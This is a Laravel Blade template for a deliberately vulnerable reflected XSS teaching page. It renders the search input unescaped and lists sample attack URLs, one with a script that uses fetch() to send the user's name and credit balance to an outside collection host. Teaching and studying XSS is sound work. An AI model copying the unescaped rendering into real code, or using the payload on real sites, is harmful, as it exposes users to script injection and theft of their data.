<x-app-layout>
    <x-slot name="header">
        <h2 class="font-semibold text-xl text-gray-800 leading-tight">
            {{ __('Reflected XSS Demo') }}
        </h2>
    </x-slot>

    <div class="py-12">
        <div class="max-w-7xl mx-auto sm:px-6 lg:px-8">
            <div class="bg-white overflow-hidden shadow-sm sm:rounded-lg">
                <div class="p-6 text-gray-900">
                    <div class="reflected-xss-demo-container">
                        <div class="text-center mb-8">
                            <h3 class="text-2xl font-bold mb-2">Reflected Cross-Site Scripting (XSS) Demo</h3>
                            <p class="text-gray-600">This page demonstrates how reflected XSS vulnerabilities can be exploited</p>
                        </div>

                        <div class="bg-red-100 border-l-4 border-red-500 p-4 mb-6">
                            <div class="flex">
                                <div class="flex-shrink-0">
                                    <svg class="h-5 w-5 text-red-500" xmlns="http://www.w3.org/2000/svg" viewBox="0 0 20 20" fill="currentColor">
                                        <path fill-rule="evenodd" d="M10 18a8 8 0 100-16 8 8 0 000 16zM8.707 7.293a1 1 0 00-1.414 1.414L8.586 10l-1.293 1.293a1 1 0 101.414 1.414L10 11.414l1.293 1.293a1 1 0 001.414-1.414L11.414 10l1.293-1.293a1 1 0 00-1.414-1.414L10 8.586 8.707 7.293z" clip-rule="evenodd" />
                                    </svg>
                                </div>
                                <div class="ml-3">
                                    <p class="text-sm text-red-700">
                                        <strong>WARNING:</strong> This page contains intentionally vulnerable code for educational purposes only.
                                        Never use this approach in production code.
                                    </p>
                                </div>
                            </div>
                        </div>

                        <div class="grid grid-cols-1 lg:grid-cols-2 gap-8">
                            <div>
                                <h4 class="text-xl font-bold mb-4">Search Products</h4>
                                <form method="GET" action="{{ route('security.reflected-xss') }}" class="mb-6">
                                    <div class="mb-4">
                                        <label class="block text-gray-700 text-sm font-bold mb-2" for="search">
                                            Search Term
                                        </label>
                                        <input name="search" class="shadow appearance-none border rounded w-full py-2 px-3 text-gray-700 leading-tight focus:outline-none focus:shadow-outline" 
                                               id="search" type="text" placeholder='Try: <script>alert("XSS Attack!")</script>' value="{{ $search ?? '' }}">
                                        <p class="text-gray-500 text-xs mt-1">Try entering: <code class="bg-gray-200 px-1">&lt;script&gt;alert("XSS Attack!")&lt;/script&gt;</code></p>
                                    </div>
                                    
                                    <div class="flex items-center justify-between">
                                        <button class="bg-red-500 hover:bg-red-700 text-white font-bold py-2 px-4 rounded focus:outline-none focus:shadow-outline" type="submit">
                                            Search
                                        </button>
                                    </div>
                                </form>

                                <div class="bg-gray-50 p-4 rounded">
                                    <h5 class="font-bold mb-2">Vulnerable Code Example:</h5>
                                    <pre class="bg-black text-green-400 p-3 rounded text-sm overflow-x-auto"><code>// VULNERABLE CODE - Reflecting unsanitized input
&lt;h2&gt;Search results for: {!! $search !!}&lt;/h2&gt;

// User info display (as mentioned in assignment)
&lt;p&gt;Welcome {{ Auth::user()->name }}&lt;/p&gt;
&lt;p&gt;Your Credit: ${{ number_format(Auth::user()->credit, 2) }}&lt;/p&gt;</code></pre>
                                </div>
                            </div>

                            <div>
                                <h4 class="text-xl font-bold mb-4">Search Results</h4>
                                
                                @if($search)
                                    <div class="bg-white border border-gray-200 rounded p-4 mb-6">
                                        <!-- VULNERABLE: Reflecting unsanitized user input -->
                                        <h2 class="text-lg font-bold mb-2">Search results for: {!! $search !!}</h2>
                                        
                                        <div class="mt-4">
                                            <p class="text-gray-600">Displaying search results for the term above...</p>
                                            
                                            <!-- Example of the user info XSS attack mentioned in assignment -->
                                            <div class="mt-6 p-4 bg-blue-50 border border-blue-200 rounded">
                                                <h3 class="font-bold mb-2">User Information (Vulnerable Display)</h3>
                                                <p>Welcome {{ Auth::user()->name }}</p>
                                                <p>Your Credit: ${{ number_format(Auth::user()->credit ?? 1000, 2) }}</p>
                                                
                                                <!-- This simulates the XSS attack mentioned in the assignment -->
                                                <!-- An attacker could craft a URL like: -->
                                                <!-- http://yoursite.com/reflected-xss-demo?search=<script>fetch('http://websecservice.localhost.com/collect?name=JohnDoe&credit=1000')</script> -->
                                            </div>
                                        </div>
                                    </div>
                                @else
                                    <div class="bg-gray-100 border border-gray-400 text-gray-700 px-4 py-3 rounded">
                                        Enter a search term to see reflected XSS in action
                                    </div>
                                @endif

                                <div class="bg-yellow-50 border border-yellow-200 rounded p-4">
                                    <h5 class="font-bold mb-2">Sample Attack URLs</h5>
                                    <p class="text-sm text-gray-600 mb-2">An attacker could send you a link like:</p>
                                    <code class="block bg-gray-800 text-green-400 p-2 rounded text-sm overflow-x-auto">
                                        http://localhost:8000/reflected-xss-demo?search=&lt;script&gt;alert('XSS Attack!')&lt;/script&gt;
                                    </code>
                                    <p class="text-sm text-gray-600 mt-2">Or for the user info attack:</p>
                                    <code class="block bg-gray-800 text-green-400 p-2 rounded text-sm overflow-x-auto">
                                        http://localhost:8000/reflected-xss-demo?search=&lt;script&gt;fetch('http://websecservice.localhost.com/collect?name={{ Auth::user()->name }}&credit={{ Auth::user()->credit ?? 1000 }}')&lt;/script&gt;
                                    </code>
                                </div>
                            </div>
                        </div>

                        <div class="mt-8 bg-yellow-50 border-l-4 border-yellow-400 p-4">
                            <div class="flex">
                                <div class="flex-shrink-0">
                                    <svg class="h-5 w-5 text-yellow-400" xmlns="http://www.w3.org/2000/svg" viewBox="0 0 20 20" fill="currentColor">
                                        <path fill-rule="evenodd" d="M18 10a8 8 0 11-16 0 8 8 0 0116 0zm-7-4a1 1 0 11-2 0 1 1 0 012 0zM9 9a1 1 0 000 2v3a1 1 0 001 1h1a1 1 0 100-2v-3a1 1 0 00-1-1H9z" clip-rule="evenodd" />
                                    </svg>
                                </div>
                                <div class="ml-3">
                                    <h3 class="text-sm font-medium text-yellow-800">How This Vulnerability Works</h3>
                                    <div class="mt-2 text-sm text-yellow-700">
                                        <ul class="list-disc pl-5 space-y-1">
                                            <li>User visits a URL with malicious script in query parameters</li>
                                            <li>Server reflects the unsanitized input directly in the HTML response</li>
                                            <li>Browser executes the malicious script in the context of the victim's session</li>
                                            <li>Attacker can steal cookies, session tokens, or other sensitive data</li>
                                        </ul>
                                    </div>
                                </div>
                            </div>
                        </div>
                    </div>
                </div>
            </div>
        </div>
    </div>
</x-app-layout>